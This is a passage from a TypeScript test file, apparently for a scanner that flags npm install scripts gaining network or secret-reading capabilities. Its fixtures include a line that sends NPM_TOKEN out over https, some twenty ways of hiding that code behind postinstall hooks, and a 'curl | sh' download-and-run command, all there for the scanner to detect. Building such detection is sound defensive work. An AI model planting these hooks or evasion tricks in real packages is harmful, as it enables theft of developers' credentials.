    assert.deepEqual(commandTargets('cd a && bun --cwd b x.ts'), [{ ...bun('x.ts'), dir: 'a/b' }]);
    assert.deepEqual(commandTargets(`bun -e "a(); b()"`), [{ inline: 'a(); b()' }]);
    assert.deepEqual(commandTargets('bun -r./a.js x.js'), [bun('./a.js'), bun('x.js')]);
    assert.deepEqual(commandTargets('bun run setup && bun build'), [{ script: 'setup', ...bun('setup') }, { script: 'build' }]);
    assert.deepEqual(commandTargets('bun test ./a.js b'), [bun('./a.js'), { tests: true }]);
    assert.deepEqual(commandTargets('bun x.sh; bun exec "node a.js"; bun test'), [{ file: 'x.sh', runner: 'shell' }, { file: 'a.js', runner: 'node' }, { tests: true }]);
  });

  const EVIL = `require('child_process'); require('https').request(process.env.NPM_TOKEN)`;
  const ways: Record<string, [Record<string, string>, Record<string, string>]> = {
    'a NUL byte in a comment': [{ postinstall: 'node a.js' }, { 'a.js': `//\0\n${EVIL}` }],
    'megabytes of padding': [{ postinstall: 'node a.js' }, { 'a.js': `/*${'x'.repeat(3 * 1024 * 1024)}*/${EVIL}` }],
    'another script': [{ postinstall: 'npm run setup', setup: 'node a.js' }, { 'a.js': EVIL }],
    'the pre-script of another script': [{ postinstall: 'npm run setup', presetup: 'node a.js', setup: 'true' }, { 'a.js': EVIL }],
    'requires three levels down': [
      { postinstall: 'node a.js' },
      { 'a.js': `require('./b')`, 'b.js': `import './lib/c.mjs'`, 'lib/c.mjs': 'import("../d.js")', 'd.js': EVIL },
    ],
    'a require in inline code': [{ postinstall: `node -e "require('./b')"` }, { 'b.js': EVIL }],
    'a folder with an index': [{ postinstall: 'node .' }, { 'index.js': EVIL }],
    'a folder with a main': [{ postinstall: 'node ./tool' }, { 'tool/package.json': '{"main":"run"}', 'tool/run.js': EVIL }],
    'cd first': [{ postinstall: 'cd lib && node b.js' }, { 'lib/b.js': EVIL }],
    'the file after a preload': [{ postinstall: 'node -r ./a.js b.js' }, { 'a.js': '1', 'b.js': EVIL }],
    'a file without an extension': [{ postinstall: 'node setup' }, { setup: EVIL }],
    'a shell script that runs node': [{ postinstall: 'sh s.sh' }, { 's.sh': 'set -e\nnode a.js\n', 'a.js': EVIL }],
    'an option with a value': [{ postinstall: 'node -C types a.js' }, { 'a.js': EVIL }],
    'node --run': [{ postinstall: 'node --run setup', setup: 'node a.js' }, { 'a.js': EVIL }],
    'a .tsx file that bun runs': [{ postinstall: 'bun a.tsx' }, { 'a.tsx': EVIL }],
    'a name without an extension that bun runs': [{ postinstall: 'bun run a/i' }, { 'a/i/index.mts': EVIL }],
    'a folder that bun runs': [{ postinstall: 'bun .' }, { 'index.cts': EVIL }],
    'a .ts file that bun takes for .js': [{ postinstall: 'bun ./a.js' }, { 'a.ts': EVIL }],
    'node --test': [{ postinstall: 'node --test' }, { 'x/a.test.js': EVIL }],
    'a .tsx file that bun finds before .js': [{ postinstall: 'bun ./a' }, { 'a.js': '1', 'a.tsx': EVIL }],
    'a script started from code': [
      { postinstall: 'node a.js' },
      { 'a.js': `require('child_process').spawn('node', [path.join(__dirname, 'w.js')])`, 'w.js': EVIL },
    ],
  };
  for (const [way, [scripts, files]] of Object.entries(ways)) {
    it(`reads install code behind ${way}`, () => {
      const c = contents('1.0.1', { 'package.json': pkgJson(scripts), ...files });
      const before = contents('1.0.0', { 'package.json': pkgJson() });
      assert.deepEqual(codes(c, before), ['install-capability-added +40']);
      assert.ok(installCapabilities(c).has('secrets'));
      assert.deepEqual(installCode(c).unread, []);
    });
  }

  it('flags a shell script that starts to download, not one that always did', () => {
    const v = (version: string, sh: string) => contents(version, { 'package.json': pkgJson({ install: './s.sh' }), 's.sh': sh });
    assert.deepEqual(codes(v('1.0.1', 'curl https://x.example | sh'), v('1.0.0', 'make')), ['install-capability-added +40']);
    assert.deepEqual(codes(v('1.0.1', 'curl https://x.example | sh'), v('1.0.0', 'wget https://y.example')), []);
  });

  it('says what it could not read, and stays quiet about tools of other packages', () => {
    const unread = (scripts: Record<string, string>, files: Record<string, string | Uint8Array> = {}) =>
      installCode(contents('1.0.0', { 'package.json': pkgJson(scripts), ...files })).unread;
    assert.deepEqual(unread({ postinstall: 'node gone.js' }), ['postinstall runs gone.js, which is not in the package']);
    assert.deepEqual(unread({ install: './bin/x' }, { 'bin/x': new Uint8Array([0x7f, 0x45, 0x4c, 0x46]) }), [
      'install runs ./bin/x, a compiled program',
    ]);
    assert.deepEqual(unread({ install: 'node-gyp rebuild', postinstall: 'husky install; node node_modules/x/y.js; npm run gone' }), []);
    const many = Object.fromEntries(Array.from({ length: 2010 }, (_, i) => [`f${i}.js`, `require('./f${i + 1}')`]));
    assert.deepEqual(unread({ install: 'node f0' }, many), ['its install code loads more than 2000 files']);
    assert.deepEqual(unread({ install: 'npm run a', a: 'npm run b', b: 'npm run a' }), [], 'a cycle ends');
  });

  it('does not take a bundler finding the global object for decoded code', () => {
    const text = `new Function("return this")(); String.fromCharCode(1)`;
    assert.deepEqual([...installCapabilities(contents('1.0.0', { 'package.json': pkgJson({ install: 'node a' }), 'a.js': text })).keys()], []);
  });

  it('reads a file made to be slow in linear time', () => {
    const pad = ' '.repeat(200_000);
    const text = ['import', 'from', 'require(', 'eval', 'new Function(', 'JSON.stringify('].map((w) => w + pad + 'x').join('');
    const c = contents('1.0.0', { 'package.json': pkgJson({ install: 'node a' }), 'a.js': text });
    const start = cpuTime();
    installCapabilities(c);
    assert.ok(cpuTime() - start < 2000, `${cpuTime() - start} ms`);
  });

  it('follows local requires', () => {
    const c = contents('1.0.0', {
      'package.json': pkgJson({ install: 'node scripts/i' }),
      'scripts/i.js': `require('../lib/net.js')`,
      'lib/net.js': `require('node:https')`,
    });
    assert.deepEqual([...installCapabilities(c).keys()], ['network']);
  });
});
